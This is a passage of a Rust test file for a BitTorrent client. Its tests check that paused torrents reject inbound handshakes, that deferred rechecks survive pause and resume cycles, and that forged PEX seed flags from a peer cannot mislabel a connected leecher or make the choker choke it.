                    .on_bytes(buf.get(..n).unwrap_or(&[]), step.saturating_add(1_100))
                    .is_err()
                {
                    return false;
                }
                if driver.is_handshake_complete() {
                    return true;
                }
            }
            driver.is_handshake_complete()
        }
    };

    assert!(
        !probe_inbound(MsePolicy::Required).await,
        "paused torrent must not answer inbound MSE SKEY handshake"
    );
    assert!(
        !probe_inbound(MsePolicy::Disabled).await,
        "paused torrent must not answer inbound plaintext BT handshake"
    );

    session
        .resume_torrent(tid)
        .await
        .unwrap_or_else(|e| panic!("resume_torrent: {e}"));
    assert!(
        probe_inbound(MsePolicy::Required).await,
        "resumed torrent must accept inbound MSE handshake"
    );

    session.shutdown().await;
}

fn build_v1_swarm_for_recheck_test(id: u64, num_pieces: u32) -> TorrentSwarm {
    use bt_bencode::{BencodeValue, encode_value};

    let piece_len = 16_384_i64;
    let total_len = i64::from(num_pieces).saturating_mul(piece_len);
    let pieces_len = usize::try_from(num_pieces).unwrap_or(1).saturating_mul(20);
    let mut info = BTreeMap::new();
    info.insert(b"length".to_vec(), BencodeValue::Int(total_len));
    info.insert(
        b"name".to_vec(),
        BencodeValue::from_utf8("recheck-test.bin"),
    );
    info.insert(b"piece length".to_vec(), BencodeValue::Int(piece_len));
    info.insert(
        b"pieces".to_vec(),
        BencodeValue::Bytes(vec![0x42_u8; pieces_len]),
    );
    let mut root = BTreeMap::new();
    root.insert(
        b"announce".to_vec(),
        BencodeValue::from_utf8("https://tracker.example/announce"),
    );
    root.insert(b"info".to_vec(), BencodeValue::Dict(info));
    let raw_torrent = encode_value(&BencodeValue::Dict(root));
    let meta = bt_metainfo::parse_torrent(&raw_torrent).unwrap_or_else(|e| panic!("parse: {e}"));

    let mut bf = bt_state::CompactBitfield::new(num_pieces);
    for p in 0..num_pieces {
        bf.set(p, true);
    }
    let now_ms = 1_000_u64;
    let mut resume = bt_state::TorrentResumeRecord::new(
        TorrentId(id),
        meta.info_hashes,
        "/downloads",
        num_pieces,
    );
    resume.have_bitfield = bf.into_bytes();
    resume.left = 0;

    let (swarm, _) = TorrentSwarm::from_metainfo(
        SwarmIdentity {
            id: TorrentId(id),
            generation: 1,
            local_peer_id: PeerId(*b"-DK0400-888888888888"),
            save_path: "/downloads".to_owned(),
        },
        meta,
        Some(&resume),
        Vec::new(),
        SwarmInitConfig::default(),
        &IpBlocklist::new(),
        now_ms,
    )
    .unwrap_or_else(|e| panic!("swarm: {e}"));
    swarm
}

#[test]
fn deferred_recheck_survives_queue_pause_manual_resume_and_pause_cycle() {
    let count_verify_effects = |effects: &[SwarmEffect]| -> Vec<u32> {
        effects
            .iter()
            .filter_map(|e| match e {
                SwarmEffect::VerifyPieceOnDisk { piece, .. } => Some(*piece),
                _ => None,
            })
            .collect()
    };

    // 1. recheck while queue_paused -> set_queue_paused(false).
    let mut s1 = build_v1_swarm_for_recheck_test(901, 4);
    let _ = s1.set_queue_paused(true, None, 2_000);
    let eff_deferred = s1.recheck();
    assert!(s1.rechecking);
    assert!(
        count_verify_effects(&eff_deferred).is_empty(),
        "queue_paused recheck must defer VerifyPieceOnDisk"
    );
    assert!(
        (0..4).all(|p| s1.has_piece(p)),
        "deferring recheck must not wipe verified pieces prematurely"
    );
    let eff_unqueue = s1.set_queue_paused(false, None, 3_000);
    assert_eq!(count_verify_effects(&eff_unqueue), vec![0, 1, 2, 3]);
    for p in 0..4 {
        let _ = s1.on_piece_verified(p, Ok(bt_disk::VerifyResult::V1Passed(p)), 3_100);
    }
    assert!(!s1.rechecking);

    // 2. recheck while queue_paused -> manual resume().
    let mut s2 = build_v1_swarm_for_recheck_test(902, 4);
    let _ = s2.set_queue_paused(true, None, 2_000);
    let _ = s2.recheck();
    let eff_resume = s2.resume(None, 3_000);
    assert_eq!(count_verify_effects(&eff_resume), vec![0, 1, 2, 3]);
    assert!(!s2.queue_paused);
    assert!(
        s2.set_queue_paused(false, None, 3_050).is_empty(),
        "subsequent set_queue_paused(false) should be a clean no-op"
    );
    for p in 0..4 {
        let _ = s2.on_piece_verified(p, Ok(bt_disk::VerifyResult::V1Passed(p)), 3_100);
    }
    assert!(
        !s2.rechecking,
        "rechecking must clear once all pieces verify after resume()"
    );

    // 3. recheck while queue_paused -> pause() -> resume() preserves verified bits and rechecks on resume.
    let mut s3 = build_v1_swarm_for_recheck_test(903, 4);
    let _ = s3.set_queue_paused(true, None, 2_000);
    let _ = s3.recheck();
    let (eff_pause, _) = s3.pause(None);
    assert!(!s3.rechecking);
    let persisted = eff_pause.iter().find_map(|e| match e {
        SwarmEffect::PersistResume(rec) => Some(rec.clone()),
        _ => None,
    });
    let rec = persisted.unwrap_or_else(|| panic!("expected PersistResume on pause"));
    assert!(
        rec.left == 0
            && rec
                .have_bitfield
                .first()
                .is_some_and(|&b| (b & 0xF0) == 0xF0),
        "pause during deferred recheck must preserve original verified bitfield, got {:02x?}",
        rec.have_bitfield
    );

    let eff_resume_after_pause = s3.resume(None, 4_000);
    assert_eq!(
        count_verify_effects(&eff_resume_after_pause),
        vec![0, 1, 2, 3],
        "resume after pause must still execute the deferred recheck"
    );
    for p in 0..4 {
        let _ = s3.on_piece_verified(p, Ok(bt_disk::VerifyResult::V1Passed(p)), 4_100);
    }
    assert!(!s3.rechecking);
}

#[test]
fn pex_seed_flag_cannot_mark_connected_leecher_as_seed_or_block_choker() {
    use bt_wire::{PexFlags, PexPeer, UtPexMsg};

    let mut swarm = build_v1_swarm_for_recheck_test(904, 4);
    let bl = IpBlocklist::new();
    let policy = CompartmentPolicy::Clearnet {
        dns_policy: DnsPolicy::InterfaceDnsOnly,
    };

    let leecher_addr = SocketAddr::from(([93, 184, 216, 90], 51_413));
    let sender_addr = SocketAddr::from(([93, 184, 216, 91], 51_413));
    let candidate_addr = SocketAddr::from(([93, 184, 216, 92], 51_413));

    let pk_leech = swarm
        .peer_table
        .insert_or_get(leecher_addr, PeerSource::Tracker, &bl)
        .unwrap_or_else(|| panic!("insert leecher"));
    let pk_sender = swarm
        .peer_table
        .insert_or_get(sender_addr, PeerSource::Tracker, &bl)
        .unwrap_or_else(|| panic!("insert sender"));

    let (tx_leech, _rx_leech) = tokio::sync::mpsc::channel(16);
    let (tx_sender, _rx_sender) = tokio::sync::mpsc::channel(16);
    let _ = swarm.on_peer_connected(
        pk_leech,
        leecher_addr,
        PeerTransportKind::Tcp,
        false,
        tx_leech,
        1_000,
    );
    let _ = swarm.on_peer_connected(
        pk_sender,
        sender_addr,
        PeerTransportKind::Tcp,
        false,
        tx_sender,
        1_000,
    );

    // Leecher declares interest so the choker should unchoke it while we seed.
    let _ = swarm.on_peer_events(
        pk_leech,
        vec![PeerWireEvent::Interested],
        &policy,
        &bl,
        1_100,
    );

    // Attacker sends UtPex claiming both the connected leecher and a fresh candidate are seeds.
    let _ = swarm.on_peer_events(
        pk_sender,
        vec![PeerWireEvent::UtPex(UtPexMsg {
            added: vec![
                PexPeer {
                    addr: leecher_addr,
                    flags: PexFlags(PexFlags::SEED),
                },
                PexPeer {
                    addr: candidate_addr,
                    flags: PexFlags(PexFlags::SEED),
                },
            ],
            dropped: Vec::new(),
            added6: Vec::new(),
            dropped6: Vec::new(),
        })],
        &policy,
        &bl,
        1_200,
    );

    let leech_entry = swarm
        .peer_table
        .get(pk_leech)
        .unwrap_or_else(|| panic!("leecher entry missing"));
    assert!(
        !leech_entry.is_seed,
        "untrusted PEX SEED flag must not overwrite connected leecher is_seed"
    );
    assert!(!leech_entry.pex_seed_hint);

    let cand_entry = swarm
        .peer_table
        .get_by_addr(candidate_addr)
        .unwrap_or_else(|| panic!("candidate entry missing"));
    assert!(
        !cand_entry.is_seed && cand_entry.pex_seed_hint,
        "PEX SEED flag on new candidate must only set pex_seed_hint, never is_seed"
    );

    let tick_effects = swarm.on_tick(25_000, &policy, None, None);
    let choked_leecher = tick_effects.iter().any(|e| {
        matches!(
            e,
            SwarmEffect::SendPeerCmd(pk, PeerTxCmd::SetAmChoking(true)) if *pk == pk_leech
        )
    });
    assert!(
        !choked_leecher,
        "choker sweep must not choke connected leecher after untrusted PEX SEED flag"
    );
    assert!(
        swarm
            .active_peers
            .get(&pk_leech)
            .is_some_and(|p| !p.am_choking),
        "connected leecher flagged via PEX must remain unchoked while seeding"
    );
}
